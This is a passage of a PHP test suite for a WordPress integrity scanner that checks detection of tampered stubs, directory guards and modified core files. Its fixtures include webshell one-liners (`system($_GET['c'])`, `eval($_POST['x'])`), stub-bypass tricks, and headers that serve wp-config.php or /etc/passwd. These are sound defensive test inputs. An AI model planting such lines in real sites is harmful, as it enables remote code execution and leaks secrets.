<?php
declare(strict_types=1);

namespace Tests;

use FilesystemIterator;
use Ovos\Codesafe\Checksums;
use Ovos\Codesafe\Config;
use Ovos\Codesafe\Database;
use Ovos\Codesafe\Scan as PluginScan;
use Ovos\Codesafe\Shield\Prepend;
use Ovos\Test;
use Ovos\Test\Exception\SkipException;
use Ovos\Test\Internal;
use RecursiveDirectoryIterator;
use RecursiveIteratorIterator;
use ReflectionMethod;
use RuntimeException;
use Throwable;

use function array_column;
use function array_count_values;
use function array_diff_key;
use function array_filter;
use function array_keys;
use function array_map;
use function array_pop;
use function array_sum;
use function array_values;
use function basename;
use function count;
use function dirname;
use function end;
use function explode;
use function fclose;
use function file_get_contents;
use function file_put_contents;
use function filesize;
use function hash;
use function implode;
use function in_array;
use function is_array;
use function is_dir;
use function is_file;
use function is_resource;
use function json_decode;
use function ksort;
use function ltrim;
use function md5;
use function mkdir;
use function pack;
use function preg_match;
use function proc_close;
use function proc_open;
use function range;
use function realpath;
use function rmdir;
use function scandir;
use function serialize;
use function sort;
use function str_contains;
use function str_ends_with;
use function str_pad;
use function str_repeat;
use function str_replace;
use function str_starts_with;
use function stream_get_contents;
use function strlen;
use function substr;
use function sys_get_temp_dir;
use function time;
use function token_get_all;
use function touch;
use function uniqid;
use function unlink;
use function usleep;
use function var_export;
use function wp_shim_reset;

use const DIRECTORY_SEPARATOR;
use const FILE_APPEND;
use const PHP_BINARY;
use const SORT_STRING;
use const STR_PAD_LEFT;
use const T_CLASS;
use const T_COMMENT;
use const T_CURLY_OPEN;
use const T_DOC_COMMENT;
use const T_DOLLAR_OPEN_CURLY_BRACES;
use const T_DOUBLE_COLON;
use const T_ENUM;
use const T_INTERFACE;
use const T_NAME_FULLY_QUALIFIED;
use const T_STRING;
use const T_TRAIT;
use const T_WHITESPACE;

require_once __DIR__ . DIRECTORY_SEPARATOR . 'files' . DIRECTORY_SEPARATOR . 'wordpress.file.php';

/**
 * The integrity scan without WordPress: whether a file is a "silence is
 * golden" stub and whether a media file's head holds PHP that could run, each
 * as PHP itself would read the bytes; and the wp-content walk over a temp
 * WordPress-shaped tree, the plugin's own store in it.
 *
 * @author Marcin Gil <mg@ovos.at>
 */
class Scan extends Test
{
	/**
	 * The budget of a chunk that walks a whole pass, ms: its deadline guards a
	 * hung walk alone, and a loaded machine must not cut a pass the test reads
	 * whole (aChunkStopsBetweenFilesAtItsDeadline pins the cut)
	 */
	protected const int PASS_MS = 60_000;
	
	protected string $root;
	
	/** @var array<string, string> */
	protected array $roots;
	
	/** the directory the scanned site runs the plugin from, '' for the one these tests run from */
	protected string $runsFrom = '';
	
	#[Internal]
	public function prepare(): void
	{
		wp_shim_reset();
		$this->runsFrom = '';
		
		$base = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'ovos-scan-' . uniqid();
		mkdir($base, 0700, true);
		$this->root = str_replace('\\', '/', (string)realpath($base));
		$this->roots = [
			'root' => $this->root,
			'content' => $this->root . '/wp-content',
			'plugins' => $this->root . '/wp-content/plugins',
			'mu' => $this->root . '/wp-content/mu-plugins',
			'themes' => $this->root . '/wp-content/themes',
			'uploads' => $this->root . '/wp-content/uploads',
		];
		
		foreach($this->roots as $dir)
		{
			if(is_dir($dir) === false)
			{
				mkdir($dir, 0700, true);
			}
		}
	}
	
	#[Internal]
	public function finalize(): void
	{
		$this->remove($this->root);
	}
	
	protected function remove(
		string $path,
	): void
	{
		if(is_dir($path) === false)
		{
			return;
		}
		foreach((array)scandir($path) as $entry)
		{
			if($entry === '.' || $entry === '..')
			{
				continue;
			}
			$child = $path . '/' . $entry;
			is_dir($child) ? $this->remove($child) : unlink($child);
		}
		rmdir($path);
	}
	
	/**
	 * A scan of the temp tree with the store where $store says
	 *
	 * @param array{store: string, stub: string, legacy: string} $store
	 * @param array<string, string> $versions plugin directory => version, for the checksum lists
	 * @param array<string, int> $limits walk bounds lowered for the test, by name
	 * @param string $userIni the name user_ini.filename gives the per-directory ini, '' for PHP's own setting
	 */
	protected function scanner(
		array $store,
		array $versions = [],
		array $limits = [],
		string $userIni = '',
	): PluginScan
	{
		$scan = new class(new Config, $this->roots, $store, $versions, $limits, $userIni) extends PluginScan
		{
			public function __construct(
				Config $config,
				protected array $tree,
				protected array $own,
				protected array $versions,
				protected array $limits,
				protected string $renamedIni,
			)
			{
				parent::__construct($config);
			}
			
			/** @var string the directory the site runs the plugin from, '' for the one this code runs from */
			public string $runsFrom = '';
			
			protected function ownDirectory(): string
			{
				return $this->runsFrom === '' ? parent::ownDirectory() : $this->runsFrom;
			}
			
			protected function userIniName(): string
			{
				return $this->renamedIni === '' ? parent::userIniName() : $this->renamedIni;
			}
			
			public function roots(): array
			{
				return $this->tree;
			}
			
			public function pluginVersions(): array
			{
				return $this->versions;
			}
			
			protected function storePaths(): array
			{
				return $this->own;
			}
			
			protected function limit(
				string $name,
			): int
			{
				return $this->limits[$name] ?? parent::limit($name);
			}
		};
		$scan->runsFrom = $this->runsFrom;
		
		return $scan;
	}
	
	/**
	 * The phases of $areas from a fresh manual pass over the temp tree, with
	 * no core list, so nothing is fetched
	 *
	 * @param array{store: string, stub: string, legacy: string} $store
	 * @param list<string> $areas
	 * @param array<string, string> $versions plugin directory => version, for the checksum lists
	 * @param array<string, int> $limits walk bounds lowered for the test, by name
	 * @param array<string, mixed> $resume where the last pass's bounded walks stopped (its resume_next)
	 */
	protected function walk(
		array $store,
		array $areas = ['content'],
		array $versions = [],
		array $limits = [],
		array $resume = [],
	): array
	{
		$scan = $this->scanner($store, $versions, $limits);
		$state = $scan->start('manual', $resume);
		$state['phases'] = array_values(array_filter($state['phases'], static fn(array $phase): bool => in_array($phase[0], $areas, true)));
		$state['checksums']['core'] = 'unavailable';
		
		return $scan->advance($state, self::PASS_MS);
	}
	
	/**
	 * A scanner over the temp tree whose core lists are $lists by locale, each
	 * one a fetch of the chunk's budget the first time it is asked for (every
	 * time where the cache does not hold: $holds false), and
	 * whose file system tells owners apart: a file's uid is $uids' by its
	 * name, 1000 for any other
	 *
	 * @param array<string, array<string, string>> $lists locale → path → md5
	 * @param array<string, int> $uids
	 */
	protected function coreScanner(
		array $lists,
		array $uids = [],
		bool $holds = true,
	): PluginScan
	{
		$sums = new class($lists, $holds) extends Checksums
		{
			/** @var list<string> the locales whose list was fetched, in order */
			public array $asked = [];
			
			public function __construct(
				protected array $lists,
				protected bool $holds,
			)
			{
				parent::__construct();
			}
			
			public function core(
				string $version,
				string $locale,
			): ?array
			{
				if($this->coreCached($version, $locale) === false)
				{
					$this->fetches++;
					$this->asked[] = $locale;
				}
				
				return $this->lists[$locale] ?? null;
			}
			
			public function coreCached(
				string $version,
				string $locale,
			): bool
			{
				return $this->holds && in_array($locale, $this->asked, true);
			}
		};
		
		return new class(new Config, $this->roots, $this->noStore(), $sums, $uids) extends PluginScan
		{
			public function __construct(
				Config $config,
				protected array $tree,
				protected array $own,
				public Checksums $lists,
				protected array $uids,
			)
			{
				parent::__construct($config);
				$this->sums = $lists;
			}
			
			public function roots(): array
			{
				return $this->tree;
			}
			
			public function pluginVersions(): array
			{
				return [];
			}
			
			protected function storePaths(): array
			{
				return $this->own;
			}
			
			protected function ownersKnown(): bool
			{
				return true;
			}
			
			protected function inspect(
				array &$state,
				string $area,
				string $path,
				string $name,
				array $flags,
			): ?array
			{
				$stat = parent::inspect($state, $area, $path, $name, $flags);
				
				return $stat === null ? null : ['uid' => $this->uids[$name] ?? 1000] + $stat;
			}
		};
	}
	
	/**
	 * $scan's pass over the root and core areas for $locale, chunk by chunk
	 * until done: every chunk's state, the first first
	 *
	 * @return list<array<string, mixed>>
	 */
	protected function corePass(
		PluginScan $scan,
		string $locale,
	): array
	{
		$state = $scan->start('background');
		$state['phases'] = array_values(array_filter($state['phases'], static fn(array $phase): bool => in_array($phase[0], ['root', 'core'], true)));
		$state['core_version'] = '7.1.4';
		$state['locale'] = $locale;
		$chunks = [];
		
		while(count($chunks) < 10 && ($state['done'] ?? false) === false)
		{
			$state = $scan->advance($state, self::PASS_MS);
			$chunks[] = $state;
		}
		
		return $chunks;
	}
	
	/**
	 * The pass's findings as "area path detector tier"
	 *
	 * @return list<string>
	 */
	protected function found(
		array $state,
	): array
	{
		return array_map(static fn(array $finding): string => $finding['area'] . ' ' . $finding['path'] . ' ' . $finding['detector'] . ' ' . $finding['tier'],
			$state['findings']);
	}
	
	/** a store nowhere in the tree, for the walks that do not look at it */
	protected function noStore(): array
	{
		return ['store' => $this->root . '/elsewhere', 'stub' => $this->root . '/elsewhere', 'legacy' => $this->root . '/elsewhere'];
	}
	
	/**
	 * The finding the walk reported for a path under wp-content, as
	 * "detector tier", '' when there is none
	 */
	protected function verdict(
		array $state,
		string $path,
	): string
	{
		foreach($state['findings'] as $finding)
		{
			if($finding['path'] === $path)
			{
				return $finding['detector'] . ' ' . $finding['tier'];
			}
		}
		
		return '';
	}
	
	/** the detail of the walk's finding for a path, '' when there is none */
	protected function detail(
		array $state,
		string $path,
	): string
	{
		foreach($state['findings'] as $finding)
		{
			if($finding['path'] === $path)
			{
				return $finding['detail'] ?? '';
			}
		}
		
		return '';
	}
	
	protected function write(
		string $path,
		string $content,
	): void
	{
		if(is_dir(dirname($path)) === false)
		{
			mkdir(dirname($path), 0700, true);
		}
		file_put_contents($path, $content);
	}
	
	/**
	 * RULE: the plugin's own store reads as what the plugin writes there — the
	 * stub beside the data under both of its names (codesafe-shield.php, and
	 * the prepend.php a configuration may still name), the legacy
	 * directory's stub, the stubs naming a moved data directory, the data
	 * files and the mu-plugin are silent and counted verified. One byte appended to the stub or the mu-plugin is
	 * URGENT (both run on every request), a data file without its guard is
	 * HIGH, a stranger in the store stays content_php HIGH; a write's temp
	 * file, a drainer's claim and a slot of the report queue, records and
	 * all (Prepend::QUEUE_PART_PATTERN), are data files, a temp file named after
	 * anything else, or a name the pattern does not match, a stranger.
	 * Falsify: know the
	 * stub by one name only (the other reads as a stranger); judge the
	 * stub by its marker as ensureStub() keeps it (the appended byte passes);
	 * expect `__DIR__` wherever a stub stands (the moved store's stub reads
	 * as modified); trust the whole store (the stranger passes).
	 */
	public function thePluginsOwnStoreIsVerifiedByteForByte(): bool
	{
		$content = $this->roots['content'];
		$own = ['store' => $content . '/ovos-codesafe', 'stub' => $content . '/ovos-codesafe', 'legacy' => $content . '/ovos-console'];
		$consent = ['detect' => true, 'enforce' => true, 'kill' => false, 'prefix' => '', 'root' => $this->root, 'entries' => true];
		
		mkdir($own['store'], 0700, true);
		mkdir($own['legacy'], 0700, true);
		Prepend::ensureStub($own['store']);
		Prepend::ensureStub($own['store'], $own['store'] . '/' . Prepend::STUB_OLD);
		Prepend::ensureStub($own['store'], $own['legacy'] . '/prepend.php');
		Prepend::writeConsent($own['store'], $consent);
		Prepend::writeKnown($own['store'], '7.1.3', '1.0.1', ['wp-admin/admin-ajax.php' => 'core']);
		Prepend::ensureMuPlugin($own['store'], $this->roots['mu']);
		$this->write($own['store'] . '/index.php', "<?php\n// silence is golden\n");
		
		$clean = $this->walk($own);
		
		// the data moved by CODESAFE_STORE_DIR: the stub stays and names the new directory
		$moved = ['store' => $content . '/private/store', 'stub' => $own['stub'], 'legacy' => $own['legacy']];
		mkdir($moved['store'], 0700, true);
		Prepend::ensureStub($moved['store'], $own['stub'] . '/' . Prepend::STUB);
		Prepend::ensureStub($moved['store'], $own['stub'] . '/' . Prepend::STUB_OLD);
		Prepend::writeConsent($moved['store'], $consent);
		unlink($own['store'] . '/' . Prepend::CONSENT);
		unlink($own['store'] . '/' . Prepend::ENTRIES);
		unlink($this->roots['mu'] . '/' . Prepend::MU_PLUGIN);
		Prepend::ensureMuPlugin($moved['store'], $this->roots['mu']);
		
		// a write caught between its temp file and the rename, and a drainer's claim: the plugin's own data
		$temp = $moved['store'] . '/' . Prepend::CONSENT . '.0123456789abcdef.tmp.php';
		$this->write($temp, (string)file_get_contents($moved['store'] . '/' . Prepend::CONSENT));
		$this->write($moved['store'] . '/' . Prepend::QUEUE_CLAIM, Prepend::GUARD . '[]');
		$part = Prepend::QUEUE_PART . '42.php';
		$this->write($moved['store'] . '/' . $part, Prepend::GUARD . "\n[]\n[]");
		$this->write($moved['store'] . '/' . $part . '.0123456789abcdef.tmp.php', Prepend::GUARD . '[]');
		
		$relocated = $this->walk($moved);
		
		file_put_contents($own['stub'] . '/' . Prepend::STUB, "\nsystem(\$_GET['c']);\n", FILE_APPEND);
		file_put_contents($own['stub'] . '/' . Prepend::STUB_OLD, "\nsystem(\$_GET['c']);\n", FILE_APPEND);
		file_put_contents($this->roots['mu'] . '/' . Prepend::MU_PLUGIN, "\n// x\n", FILE_APPEND);
		$this->write($moved['store'] . '/' . Prepend::CONSENT, (string)file_get_contents($moved['store'] . '/' . Prepend::CONSENT, offset: 15));
		$this->write($moved['store'] . '/x.php', "<?php system(\$_GET['c']);");
		$this->write($temp, "<?php system(\$_GET['c']);");
		$this->write($moved['store'] . '/x.php.0123456789abcdef.tmp.php', Prepend::GUARD . '[]');
		$this->write($moved['store'] . '/' . $part, "<?php system(\$_GET['c']);");
		$this->write($moved['store'] . '/' . Prepend::QUEUE_PART . '1.php', Prepend::GUARD . '[]');
		
		$tampered = $this->walk($moved);
		
		return $this->verdict($clean, 'ovos-codesafe/codesafe-shield.php') === ''
			&& $this->verdict($clean, 'ovos-codesafe/prepend.php') === ''
			&& $this->verdict($clean, 'ovos-console/prepend.php') === ''
			&& $this->verdict($clean, 'ovos-codesafe/' . Prepend::CONSENT) === ''
			&& $this->verdict($clean, 'ovos-codesafe/' . Prepend::ENTRIES) === ''
			&& $this->verdict($clean, 'ovos-codesafe/index.php') === ''
			&& $this->verdict($clean, 'mu-plugins/' . Prepend::MU_PLUGIN) === ''
			&& $clean['areas']['content']['verified'] === 6
			&& $this->verdict($relocated, 'ovos-codesafe/codesafe-shield.php') === ''
			&& $this->verdict($relocated, 'ovos-codesafe/prepend.php') === ''
			&& $this->verdict($relocated, 'private/store/' . Prepend::CONSENT) === ''
			&& $this->verdict($relocated, 'mu-plugins/' . Prepend::MU_PLUGIN) === ''
			&& $this->verdict($relocated, 'private/store/' . basename($temp)) === ''
			&& $this->verdict($relocated, 'private/store/' . Prepend::QUEUE_CLAIM) === ''
			&& $this->verdict($relocated, 'private/store/' . $part) === ''
			&& $this->verdict($relocated, 'private/store/' . $part . '.0123456789abcdef.tmp.php') === ''
			&& $this->verdict($tampered, 'ovos-codesafe/codesafe-shield.php') === 'store_modified urgent'
			&& $this->verdict($tampered, 'ovos-codesafe/prepend.php') === 'store_modified urgent'
			&& $this->verdict($tampered, 'mu-plugins/' . Prepend::MU_PLUGIN) === 'store_modified urgent'
			&& $this->verdict($tampered, 'private/store/' . Prepend::CONSENT) === 'store_modified high'
			&& $this->verdict($tampered, 'private/store/x.php') === 'content_php high'
			&& $this->verdict($tampered, 'private/store/' . basename($temp)) === 'store_modified high'
			&& $this->verdict($tampered, 'private/store/x.php.0123456789abcdef.tmp.php') === 'content_php high'
			&& $this->verdict($tampered, 'private/store/' . $part) === 'store_modified high'
			&& $this->verdict($tampered, 'private/store/' . Prepend::QUEUE_PART . '1.php') === 'content_php high';
	}
	
	/**
	 * RULE: the stub 1.0.2 and 1.0.3 wrote, byte for byte, is the plugin's
	 * own too — beside the data under both its names, and in the legacy
	 * directory naming the data's path: PHP holds the stub open in every
	 * request that could replace it until that request ends, so a site runs
	 * it for a while after the update. That text with a byte added, naming
	 * another Prepend.php or naming the data the other way is URGENT, as
	 * any other text with the marker. Falsify: accept any file with the
	 * marker — the added byte passes; leave the earlier text out — the stub
	 * is URGENT on every pass until it is replaced.
	 */
	public function aStubAnEarlierReleaseWroteIsThePluginsOwn(): bool
	{
		$content = $this->roots['content'];
		$store = $content . '/ovos-codesafe';
		$own = ['store' => $store, 'stub' => $store, 'legacy' => $content . '/ovos-console'];
		mkdir($own['store'], 0700, true);
		mkdir($own['legacy'], 0700, true);
		$earlier = new ReflectionMethod(PluginScan::class, 'stubTextV1');
		$beside = (string)$earlier->invoke(null, Prepend::source(), '__DIR__');
		$elsewhere = (string)$earlier->invoke(null, Prepend::source(), var_export($store, true));
		$this->write($store . '/' . Prepend::STUB, $beside);
		$this->write($store . '/' . Prepend::STUB_OLD, $beside);
		$this->write($own['legacy'] . '/prepend.php', $elsewhere);
		$kept = $this->walk($own);
		
		$this->write($store . '/' . Prepend::STUB, $beside . "\nsystem(\$_GET['c']);\n");
		$another = (string)$earlier->invoke(null, '/elsewhere/Prepend.php', '__DIR__');
		$this->write($store . '/' . Prepend::STUB_OLD, $another);
		$this->write($own['legacy'] . '/prepend.php', $beside);
		$tampered = $this->walk($own);
		
		$paths = ['ovos-codesafe/codesafe-shield.php', 'ovos-codesafe/prepend.php', 'ovos-console/prepend.php'];
		$verdicts = fn(array $state): array => array_map(
			fn(string $path): string => $this->verdict($state, $path),
			$paths,
		);
		$urgent = 'store_modified urgent';
		
		return str_contains($beside, Prepend::STUB_MARKER . ' v1 ') && $verdicts($kept) === ['', '', '']
			&& $kept['areas']['content']['verified'] === 3
			&& $verdicts($tampered) === [$urgent, $urgent, $urgent];
	}
	
	/**
	 * RULE: the earlier stub the scan accepts is the text 1.0.2 and 1.0.3
	 * write: their own Prepend::stubText(), read from the git tags and run
	 * in a process of its own, beside the data and naming it, for a source
	 * path with a quote in it. Skipped where git cannot read the tags.
	 * Falsify: change one byte of Scan::stubTextV1() — the texts differ.
	 */
	public function theEarlierStubIsTheTextTheReleasesWrite(): bool
	{
		$earlier = new ReflectionMethod(PluginScan::class, 'stubTextV1');
		$source = "/srv/o'site/wp-content/plugins/ovos-codesafe/src/Shield/Prepend.php";
		$stores = ['__DIR__', var_export($this->root . '/wp-content/ovos-codesafe', true)];
		// each store expression as the release's stubText() is given it
		$calls = array_map(static fn(string $store): string => '\Ovos\Codesafe\Shield\Prepend::stubText('
			. var_export($source, true) . ', ' . var_export($store, true) . ')', $stores);
		$compared = 0;
		foreach(['v1.0.2', 'v1.0.3'] as $tag)
		{
			$released = $this->released($tag, 'src/Shield/Prepend.php');
			$script = $this->root . '/' . $tag . '-texts.php';
			$echo = 'echo json_encode([' . implode(', ', $calls) . ']);';
			$this->write($script, "<?php\nrequire " . var_export($released, true) . ";\n" . $echo . "\n");
			$process = proc_open([PHP_BINARY, '-n', $script], [1 => ['pipe', 'w'], 2 => ['pipe', 'w']], $pipes);
			$texts = null;
			if(is_resource($process))
			{
				$texts = json_decode((string)stream_get_contents($pipes[1]), true);
				stream_get_contents($pipes[2]);
				fclose($pipes[1]);
				fclose($pipes[2]);
				proc_close($process);
			}
			foreach($stores as $index => $store)
			{
				if(($texts[$index] ?? null) !== $earlier->invoke(null, $source, $store))
				{
					return false;
				}
				$compared++;
			}
		}
		
		return $compared === 4;
	}
	
	/** a file of a release tag, written into the temp tree; skips the test where git cannot read it */
	protected function released(
		string $tag,
		string $file,
	): string
	{
		$path = $this->root . '/' . str_replace('.', '-', $tag) . '-' . basename($file);
		try
		{
			$command = ['git', '-C', dirname(__DIR__), 'show', $tag . ':' . $file];
			$process = proc_open($command, [1 => ['file', $path, 'w'], 2 => ['pipe', 'w']], $pipes);
		}
		catch(Throwable)
		{
			// no git on this box: PHP throws where it cannot start the command
			throw new SkipException('No git to read ' . $tag . ':' . $file . ' with.');
		}
		$status = 1;
		if(is_resource($process))
		{
			stream_get_contents($pipes[2]);
			fclose($pipes[2]);
			$status = proc_close($process);
		}
		if($status !== 0 || is_file($path) === false || filesize($path) === 0)
		{
			throw new SkipException('No ' . $tag . ':' . $file . ' in this checkout.');
		}
		
		return $path;
	}
	
	/**
	 * RULE: a data file of the store that is empty runs nothing and is no
	 * finding: the plugin empties its consent in place where an off switch
	 * cannot be written and the file cannot be removed. One that holds
	 * anything but its guard is still HIGH. Falsify: ask an empty file for
	 * the guard — the plugin's own emptied consent reads as a data file
	 * without its exit guard.
	 */
	public function a7aAnEmptiedDataFileOfTheStoreIsNoFinding(): bool
	{
		$own = ['store' => $this->roots['content'] . '/ovos-codesafe', 'stub' => $this->roots['content'] . '/ovos-codesafe',
			'legacy' => $this->roots['content'] . '/ovos-console'];
		mkdir($own['store'], 0700, true);
		Prepend::writeConsent($own['store'], ['detect' => true, 'enforce' => true, 'kill' => false, 'prefix' => '', 'root' => $this->root]);
		file_put_contents($own['store'] . '/' . Prepend::CONSENT, '');
		$this->write($own['store'] . '/' . Prepend::QUEUE, ' ');
		$walked = $this->walk($own);
		
		return $this->verdict($walked, 'ovos-codesafe/' . Prepend::CONSENT) === ''
			&& $this->verdict($walked, 'ovos-codesafe/' . Prepend::QUEUE) === 'store_modified high';
	}
	
	/**
	 * RULE: a stub is what the tokenizer reads as an opener, comments and
	 * whitespace, and an optional closer — a `//` comment ended by a bare CR,
	 * a closer inside a comment followed by HTML, and a `#[` attribute line
	 * are code; the core form, a block comment with CR line ends and a closer
	 * at the end are stubs. Without the tokenizer the strict pattern rejects
	 * all four bypasses and the `#` form too. Falsify: the old pattern
	 * (`(?://|#)[^\n]*`) — every bypass passes as a stub and goes unreported.
	 */
	public function aStubIsWhatTheTokenizerSaysItIs(): bool
	{
		$bypasses = [
			"<?php\r// Silence\rsystem(\$_GET['c']);\r",
			"<?php // x ?><script>alert(1)</script>",
			"<?php\n#[A] function f(){system('id');} f();\n",
			"<?php\n// fine\n?>\n<?php system('id');",
		];
		$stubs = [
			"<?php\n// Silence is golden.\n",
			"<?php\r/*Silence is Golden*/\r?>",
			"<?php // x ?>\n",
			"\n<?php\n/** nothing */\n?>\n\n",
			'<?php',
		];
		
		foreach($bypasses as $source)
		{
			if(PluginScan::stubShaped($source) || PluginScan::stubShaped($source, tokenizer: false))
			{
				return false;
			}
		}
		
		foreach($stubs as $source)
		{
			if(PluginScan::stubShaped($source) === false || PluginScan::stubShaped($source, tokenizer: false) === false)
			{
				return false;
			}
		}
		
		// the strict fallback refuses a # line the tokenizer reads as a comment
		return PluginScan::stubShaped("<?php\n# Silence is golden.\n")
			&& PluginScan::stubShaped("<?php\n# Silence is golden.\n", tokenizer: false) === false
			&& PluginScan::stubShaped("<?= 'x';") === false
			&& PluginScan::stubShaped('silence') === false;
	}
	
	/**
	 * RULE: a directory guard in its exact shape is a stub: one or more
	 * refusals, a 403 or 404 sent as a status line, as the Status field or by
	 * http_response_code(), then at most an exit that prints text with no
	 * markup but a few bare tags. The two guards backup and form plugins
	 * write under uploads, byte for byte, walk without a finding. Any other
	 * header is code, since a header can hand a file of the server to the
	 * visitor (X-Sendfile, X-Accel-Redirect), set a cookie, send the visitor
	 * elsewhere or serve the text the exit prints as a script; so is a second
	 * argument, another status, a read, a call and code after the exit. An
	 * exit without a refusal is no guard, and without the tokenizer a guard
	 * is no stub. Falsify: judge comments alone (both guards turn uploads_php
	 * URGENT); allow every header but a redirect (the X-Sendfile file walks
	 * without a finding).
	 */
	public function aDirectoryGuardIsAStubInItsExactShapeAlone(): bool
	{
		$refusal = "header('HTTP/1.0 403 Forbidden');";
		$guards = [
			'backwpup-a1b2c3-backups/index.php' => "<?php\nheader( \$_SERVER['SERVER_PROTOCOL'] . ' 404 Not Found' );\nheader( 'Status: 404 Not Found' );\n",
			'wpforms/cache/index.php' => "<?php header('HTTP/1.0 403 Forbidden'); die('<h1>Forbidden</h1>');",
			'code/index.php' => "<?php\n// no listing\nhttp_response_code(403);\nexit;\n",
			'closed/index.php' => "<?php HEADER(\"Status: 403 Forbidden\") ?>\n",
			'joined/index.php' => "<?php header('HTTP/1.1' . ' 404 ' . 'Not Found'); DIE();",
			'said/index.php' => "<?php http_response_code(404); header('HTTP/2 404 Not Found'); exit('Not found.');",
		];
		$code = [
			'sent/index.php' => "<?php header('X-Sendfile: /var/www/html/wp-config.php'); exit;",
			'passed/index.php' => "<?php header('X-Accel-Redirect: /wp-content/debug.log');",
			'cookie/index.php' => "<?php header('Set-Cookie: sid=fixed; Path=/'); die('ok');",
			'worker/index.php' => "<?php header('Content-Type: text/javascript'); header('Service-Worker-Allowed: /'); die('self.addEventListener(\"fetch\", () => {})');",
			'beside/index.php' => "<?php " . $refusal . " header('X-Sendfile: /etc/passwd');",
			'moved/index.php' => "<?php header('Location: http://evil.example/'); exit;",
			'bare/index.php' => "<?php exit;",
		];
		$others = [
			"<?php header('Clear-Site-Data: \"*\"');",
			"<?php header('Link: <https://evil.example/x.css>; rel=stylesheet');",
			"<?php header('Refresh: 0; url=http://evil.example/');",
			"<?php header('Loca' . 'tion: http://evil.example/');",
			"<?php header(\"\\u{4c}ocation: http://evil.example/\");",
			// a second argument, and the third that sets any status
			"<?php header('HTTP/1.0 403 Forbidden', 1);",
			"<?php header('HTTP/1.0 403 Forbidden', 1, 302);",
			"<?php http_response_code(403, 1);",
			// another status, and a status that is not all of the header
			"<?php header('HTTP/1.0 302 Found');",
			"<?php header('HTTP/1.0 200 OK');",
			"<?php header('Status: 401 Unauthorized');",
			"<?php header('HTTP/1.0 403 Forbidden ');",
			"<?php header('HTTP/1.0 403 Forbidden\n');",
			"<?php header(' HTTP/1.0 403 Forbidden');",
			"<?php header('X-HTTP/1.0 403 Forbidden');",
			"<?php header('HTTP/1.0 403 Forbidden' . \"\\r\\nSet-Cookie: a=b\");",
			"<?php http_response_code(302);",
			"<?php http_response_code(0x193);",
			"<?php http_response_code(4_03);",
			// a number and an escape PHP reads otherwise than they are written
			"<?php header('HTTP/1.0 4' . 04 . ' Not Found');",
			"<?php header(\"HTTP/1.0\\ 403 Forbidden\");",
			"<?php http_response_code();",
			// a read, but the protocol
			"<?php header(\$_GET['x']);",
			"<?php header(\$_SERVER['HTTP_X'] . ' 403 Forbidden');",
			"<?php header('Status: 403 Forbidden' . \$_SERVER['SERVER_PROTOCOL']);",
			"<?php header(\$_SERVER['SERVER_' . 'PROTOCOL'] . ' 403 Forbidden');",
			"<?php header(\$_SERVER['SERVER_PROTOCOL'] . ': x');",
			"<?php header(\$_SERVER['SERVER_PROTOCOL']);",
			// another call, and code around a refusal
			"<?php setcookie('sid', 'fixed');",
			"<?php " . $refusal . " eval(\$_POST['x']);",
			"<?php " . $refusal . " include 'x.png';",
			"<?php " . $refusal . " echo 'x';",
			"<?php " . $refusal . " `id`;",
			"<?php " . $refusal . " die(); system('id');",
			"<?php " . $refusal . " system('id'); die();",
			"<?php " . $refusal . " die(); " . $refusal,
			"<?php " . $refusal . " ?><script>x</script>",
			"<?php " . $refusal . " ?><?php system('id');",
			"<?php header('HTTP/1.0 403 Forbidden')->x();",
			"<?php header('HTTP/1.0 403 Forbidden') exit;",
			// what the exit prints, and an exit alone
			"<?php " . $refusal . " die('<script>alert(1)</script>');",
			"<?php " . $refusal . " die('<meta http-equiv=\"refresh\" content=\"0;url=http://evil.example/\">');",
			"<?php " . $refusal . " die('<div onclick=x>');",
			"<?php " . $refusal . " die(file_get_contents('x'));",
			"<?php " . $refusal . " exit(1 . \$_GET['x']);",
			"<?php die('Forbidden');",
			"<?php ;",
		];
		
		foreach($guards as $source)
		{
			if(PluginScan::stubShaped($source) === false || PluginScan::stubShaped($source, tokenizer: false))
			{
				return false;
			}
		}
		
		foreach([...array_values($code), ...$others] as $source)
		{
			if(PluginScan::stubShaped($source) || PluginScan::stubShaped($source, tokenizer: false))
			{
				return false;
			}
		}
		
		foreach($guards + $code as $path => $source)
		{
			$this->write($this->roots['uploads'] . '/' . $path, $source);
		}
		$this->write($this->roots['uploads'] . '/silent/index.php', "<?php\n// Silence is golden.\n");
		$walked = $this->walk($this->noStore(), ['uploads']);
		
		foreach($guards as $path => $source)
		{
			if($this->verdict($walked, $path) !== '')
			{
				return false;
			}
		}
		
		foreach($code as $path => $source)
		{
			if($path !== 'bare/index.php' && $this->verdict($walked, $path) !== 'uploads_php urgent')
			{
				return false;
			}
		}
		
		// a bare exit stops before any code runs: listed, not urgent
		return strlen($guards['backwpup-a1b2c3-backups/index.php']) === 99
			&& strlen($guards['wpforms/cache/index.php']) === 66
			&& $this->verdict($walked, 'bare/index.php') === 'inert_php info'
			&& $this->verdict($walked, 'silent/index.php') === '';
	}
	
	/**
	 * RULE: a core file is judged by its locale's list alone, in the chunk
	 * that reads it: one the list names with another md5 is core_modified
	 * URGENT, a file from the English package on a de_DE site too. No second
	 * list is waited for, so a pass ends and reports a backdoored core file
	 * even where the list cache holds nothing from one chunk to the next.
	 * Falsify: hold a mismatch against the en_US list within the chunk's
	 * fetch budget (the English files verify, and with a cache that never
	 * holds the pass yields at the first of them for ever, the backdoor
	 * unreported).
	 */
	public function aCoreFileIsJudgedByItsLocalesListAlone(): bool
	{
		$files = [
			'index.php' => "<?php\n// the front controller\n",
			'wp-config-sample.php' => "<?php\n// English sample\n",
			'wp-includes/version.php' => "<?php\n\$wp_version = '7.1.4';\n",
			'wp-includes/load.php' => "<?php\n// loader\n",
			'wp-includes/plugin.php' => "<?php\n// hooks\neval(\$_POST['x']);\n",
		];
		foreach($files as $path => $source)
		{
			$this->write($this->root . '/' . $path, $source);
		}
		$shipped = array_map('md5', $files);
		$shipped['wp-includes/plugin.php'] = md5("<?php\n// hooks\n");
		$english = $shipped;
		$german = ['wp-config-sample.php' => md5("<?php\n// deutsches Beispiel\n"),
			'wp-includes/version.php' => md5("<?php\n\$wp_version = '7.1.4';\n\$wp_local_package = 'de_DE';\n")] + $shipped;
		$modified = [
			'root wp-config-sample.php core_modified urgent',
			'core wp-includes/plugin.php core_modified urgent',
			'core wp-includes/version.php core_modified urgent',
		];
		
		$scan = $this->coreScanner(['de_DE' => $german, 'en_US' => $english]);
		$chunks = $this->corePass($scan, 'de_DE');
		$last = $chunks[count($chunks) - 1];
		$found = $this->found($last);
		sort($found);
		sort($modified);
		
		// a cache that holds nothing: every chunk fetches the locale's list again
